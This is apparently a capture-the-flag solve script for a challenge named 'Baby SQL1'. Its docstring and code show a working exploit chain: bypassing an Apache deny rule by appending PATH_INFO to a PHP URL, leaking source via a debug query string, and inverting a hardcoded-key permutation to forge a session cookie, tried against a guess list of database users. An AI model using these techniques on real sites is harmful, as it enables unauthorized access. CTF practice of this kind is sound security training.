#!/usr/bin/env python3
"""
Baby SQL1 - solve.py

403 bypass:
  - /debug.php and /query.php are both blocked by an Apache <FilesMatch>/<Files>
    "Require all denied" that only matches the EXACT literal filename.
  - Appending any PATH_INFO segment, e.g. /debug.php/x, changes REQUEST_URI so
    the Apache deny rule no longer matches, while mod_php still resolves
    SCRIPT_FILENAME to the real debug.php and executes it (CGI/FastCGI PATH_INFO
    is not matched by the directive). This reaches live PHP code behind the 403.
  - debug.php ALSO has a dev backdoor: a literal query string debug=true (either
    on the exact path or combined with PATH_INFO) makes it highlight_file(__FILE__)
    and dump its own source before any other logic runs. query.php does not have
    this behavior (or crashes before reaching it) - it fails closed with a 500 for
    any PATH_INFO request we tried.

Auth-forgery vulnerability (the actual bug), found in leaked debug.php source:
  - debug.php gates the flag behind a cookie CUSTOM_SESSION: 32 hex chars, which
    must satisfy hash_equals(session_target(CURRENT_USER), forward_permutation(raw)).
  - forward_permutation is a 24-round Feistel-like XOR permutation keyed entirely
    by a HARDCODED constant SESSION_SEED = '1a2b3czzPk' baked into the leaked
    source. Because the primitive is just XOR/HMAC-derived round functions, it is
    trivially invertible -- we don't need to brute force anything: given the
    target current_user string, we compute session_target(user) and run the
    permutation backwards to derive a forged, valid CUSTOM_SESSION cookie.
  - This is a textbook "security through a secret permutation, but the secret is
    shipped to the client via a debug source-leak" bug.

Blocker hit during this run: database_connection() (used by both query.php and
the debug.php auth-check branch) throws for EVERY request regardless of payload
-- confirmed by sending malformed/empty/well-formed cookies and getting 500
"Internal Server Error" every time, while DB-independent code paths (static
pages, debug.php?debug=true source dump) kept working throughout. This points to
the MySQL backend for this specific challenge instance being down/unreachable,
not a flaw in the exploit logic. If you get a fresh/live instance, this script
should recover the flag outright, PROVIDED you can learn the DB's
`SELECT CURRENT_USER` string (see guess list below / extend via any other leak).
"""
import hmac
import hashlib
import struct
import sys

import requests

BASE = "https://web04-54f01fb153d9.59.153.245.188.sslip.io"  # Replace with live instance URL
SESSION_SEED = b"1a2b3czzPk"
ROUNDS = 24


def hmac_sha256(key: bytes, msg: bytes) -> bytes:
    return hmac.new(key, msg, hashlib.sha256).digest()


def round_mask(half: bytes, rnd: int) -> bytes:
    round_bytes = struct.pack(">I", rnd)
    round_key = hmac_sha256(SESSION_SEED, b"SQL1/ROUND-KEY\x00" + round_bytes)
    return hmac_sha256(round_key, b"SQL1/ROUND-DATA\x00" + half + round_bytes)[:8]


def whitening_mask(domain: bytes) -> bytes:
    return hmac_sha256(SESSION_SEED, b"SQL1/WHITEN\x00" + domain)[:16]


def session_target(user: str) -> bytes:
    user_b = user.encode()
    payload = struct.pack(">I", len(user_b)) + user_b
    return hmac_sha256(SESSION_SEED, b"SQL1/TARGET\x00" + payload)[:16]


def xorb(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def forward_permutation(state: bytes) -> bytes:
    state = xorb(state, whitening_mask(b"INPUT"))
    left, right = state[:8], state[8:]
    for r in range(ROUNDS):
        nl = right
        nr = xorb(left, round_mask(right, r))
        left, right = nl, nr
    return xorb(left + right, whitening_mask(b"OUTPUT"))


def inverse_permutation(y: bytes) -> bytes:
    s = xorb(y, whitening_mask(b"OUTPUT"))
    left, right = s[:8], s[8:]
    for r in range(ROUNDS - 1, -1, -1):
        right_prev = left
        left_prev = xorb(right, round_mask(right_prev, r))
        left, right = left_prev, right_prev
    s0 = left + right
    return xorb(s0, whitening_mask(b"INPUT"))


def forge_cookie(current_user: str) -> str:
    target = session_target(current_user)
    raw = inverse_permutation(target)
    return raw.hex()


def leak_debug_source(session: requests.Session) -> str:
    """403 bypass via query string dev backdoor."""
    r = session.get(f"{BASE}/debug.php", params={"debug": "true"}, verify=False)
    return r.text


def try_cookie(session: requests.Session, cookie_hex: str) -> requests.Response:
    """403 bypass via PATH_INFO, then present a forged CUSTOM_SESSION cookie."""
    return session.get(
        f"{BASE}/debug.php/x",
        cookies={"CUSTOM_SESSION": cookie_hex},
        verify=False,
    )


def main() -> None:
    s = requests.Session()

    print("[*] Confirming 403 bypass + leaking debug.php source via ?debug=true ...")
    src = leak_debug_source(s)
    if "SESSION_SEED" in src:
        print("[+] Source leak confirmed, SESSION_SEED recovered from live response.")
    else:
        print("[-] Could not leak source this run (instance may be down).")

    guesses = [
        "root@localhost", "root@%", "app@%", "app@localhost", "ctf@%", "user@%",
        "babysql@%", "sql1@%", "web@%", "db@%", "mysql@%", "app_user@%",
        "webapp@%", "query@%", "invoice@%", "cscv@%", "challenge@%",
    ]
    if len(sys.argv) > 1:
        guesses = sys.argv[1:]

    for user in guesses:
        cookie = forge_cookie(user)
        r = try_cookie(s, cookie)
        if "session invalid" not in r.text and r.status_code == 200:
            print(f"[+] current_user={user!r} cookie={cookie}")
            print(f"[+] FLAG: {r.text.strip()}")
            return
        print(f"[.] {user!r} -> {r.status_code} {r.text[:60]!r}")

    print("[-] BLOCKED: no guessed current_user forged a working session, and/or the "
          "backend DB for this instance is down (every DB-touching request returns "
          "500 regardless of cookie content/format). See writeup.md.")


if __name__ == "__main__":
    main()
